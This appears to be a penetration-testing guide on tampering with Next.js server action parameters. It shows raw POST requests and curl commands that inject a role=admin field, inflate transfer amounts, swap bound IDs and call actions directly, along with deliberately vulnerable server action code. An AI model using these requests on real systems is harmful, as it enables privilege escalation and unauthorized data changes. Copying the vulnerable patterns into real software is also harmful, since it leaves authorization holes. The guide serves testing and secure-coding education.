# Next.js Server Action Parameter Tampering

## Overview

Next.js server actions are server-side functions invoked from client components via POST requests, exposed as HTTP endpoints identified by action IDs. Client controls serialized arguments — any client-side validation can be bypassed by intercepting and modifying the POST request. Closured variables and bound arguments from `bind()` are sent as encrypted payloads that may be manipulable depending on implementation.

## Server Action Architecture

When component uses server action:

```javascript
"use server"
export async function updateProfile(formData) {
    const name = formData.get("name");
    const role = formData.get("role");  // Intended to be read-only from client
    await db.users.update({ name, role });
}
```

Client sends:

```http
POST /dashboard HTTP/1.1
Host: target.example.com
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary
Next-Action: abc123def456789

------WebKitFormBoundary
Content-Disposition: form-data; name="1_name"

John Doe
------WebKitFormBoundary
Content-Disposition: form-data; name="1_role"

admin
------WebKitFormBoundary--
```

`Next-Action` header contains action ID (hash derived from function's module path and export name). Form data contains serialized arguments.

## Action ID Discovery and Enumeration

Action IDs are deterministic hashes. They can be found by:

1. **Inspecting page source**: search for `action` attributes in rendered forms or `$$ACTION_` references in JavaScript bundle
2. **Intercepting requests**: capture POST requests with `Next-Action` headers in Caido
3. **JavaScript bundle analysis**: search for action ID strings in `/_next/static/chunks/`

```bash
# Search JavaScript bundles for action IDs
curl -s "https://target.example.com/_next/static/chunks/app/page.js" | \
  grep -oE '[a-f0-9]{32,40}'
```

Once action ID is known, it can be called directly without using application's UI:

```bash
# Direct server action invocation
curl -X POST "https://target.example.com/dashboard" \
  -H "Next-Action: abc123def456789" \
  -H "Content-Type: multipart/form-data; boundary=----Boundary" \
  --data-binary $'------Boundary\r\nContent-Disposition: form-data; name="1_userId"\r\n\r\nusr_other_user\r\n------Boundary--'
```

## Parameter Manipulation Bypassing Client-Side Validation

Client-side forms often restrict which fields can be submitted or validate values before calling server action. Intercepting POST request bypasses these restrictions:

### Example: Hidden role field

```javascript
// Client component
function ProfileForm() {
    return (
        <form action={updateProfile}>
            <input name="name" />
            {/* Role field is not in the form — client can't modify it... or can they? */}
        </form>
    );
}

// Server action
"use server"
async function updateProfile(formData) {
    const name = formData.get("name");
    const role = formData.get("role");  // Not in the form, but accepted if sent
    if (role) {
        await db.users.update({ name, role });  // Role change accepted
    }
}
```

**Attack**: add `role` field to intercepted POST request:

```http
POST /profile HTTP/1.1
Next-Action: action_id
Content-Type: multipart/form-data; boundary=----B

------B
Content-Disposition: form-data; name="1_name"

John Doe
------B
Content-Disposition: form-data; name="1_role"

admin
------B--
```

### Example: Numeric range bypass

```javascript
// Client validation: amount must be 1-100
// Server action trusts the value without re-validating
"use server"
async function transferFunds(formData) {
    const amount = parseInt(formData.get("amount"));
    const to = formData.get("recipient");
    await performTransfer(amount, to);  // No server-side range check
}
```

**Attack**: submit `amount=999999` by modifying intercepted request.

## Closured Variable Tampering

When server action uses `.bind()` to capture variables, bound arguments are serialized and sent with request:

```javascript
// Client component
function DeleteButton({ itemId }) {
    const deleteItem = deleteAction.bind(null, itemId);
    return <button formAction={deleteItem}>Delete</button>;
}

// Server action
"use server"
async function deleteAction(itemId) {
    await db.items.delete(itemId);  // Trusts the bound itemId
}
```

Bound `itemId` is included in POST request as encrypted or encoded payload. If encryption is weak or attacker can substitute one encrypted payload for another, they can delete arbitrary items.

**Testing bound arguments:**

1. Capture legitimate server action POST for deleting your own item
2. Capture another POST for different item
3. Compare payloads to identify bound argument encoding
4. Attempt to modify bound argument to target another user's item

```http
POST /items HTTP/1.1
Next-Action: delete_action_id
Content-Type: multipart/form-data; boundary=----B

------B
Content-Disposition: form-data; name="1_$ACTION_ID_delete_action_id"

# Encrypted/encoded bound argument — try substituting values
------B--
```

## Server Action Without Authentication

Server actions are POST endpoints that can be called by any authenticated or unauthenticated client. If action does not independently verify caller's identity and permissions, it may be callable without proper authorization:

```javascript
// Vulnerable: no auth check in the action itself
"use server"
async function adminDeleteUser(userId) {
    await db.users.delete(userId);
    // Relies on middleware or page-level auth — but the action endpoint
    // can be called directly, bypassing middleware (see middleware bypass)
}
```

**Combined with middleware bypass (CVE-2025-29927):** if middleware is bypassed and server action has no internal auth check, attacker can invoke admin-only actions without authentication.

## Detection Methodology

1. **Intercept server action requests** in Caido: filter for POST requests with `Next-Action` header
2. **Enumerate action parameters**: compare form fields in request with fields visible in UI. Try adding fields that exist in server action but not in client form.
3. **Test parameter type coercion**: send string values where numbers are expected, arrays where strings are expected, and observe server behavior
4. **Test bound argument manipulation**: capture multiple action requests with different bound arguments and attempt substitution
5. **Test action authorization**: call action endpoint without authentication cookies and with different user sessions to verify per-action auth checks

## Validation and Impact

**CONFIRM:** Intercept server action POST, add or modify parameter that is not present in client-side form, and observe server processing modified value (e.g., role change, amount modification, accessing another user's data).

**EXPLOIT:** Achieve privilege escalation by adding role parameter, manipulate financial transactions by modifying amounts, or access/delete other users' resources by tampering with bound IDs.

**Severity:** **P1** for role escalation or unauthorized admin actions. **P2** for accessing or modifying other users' data via IDOR in action parameters. **P3** for bypassing client-side validation without meaningful security impact.

## Key Takeaways

- Server actions are HTTP endpoints. All input must be validated server-side, regardless of client-side form restrictions.
- Never trust `formData` fields to be limited to what client form contains. Any field can be added by intercepting request.
- Bound arguments (`.bind()`) provide convenience, not security. They should not be trusted as tamper-proof.
- Every server action must independently verify authentication and authorization. Do not rely on middleware or page-level checks — action endpoint may be callable directly.
- Action IDs are not secret — they are deterministic hashes visible in client bundle. Knowing action ID is sufficient to invoke action.
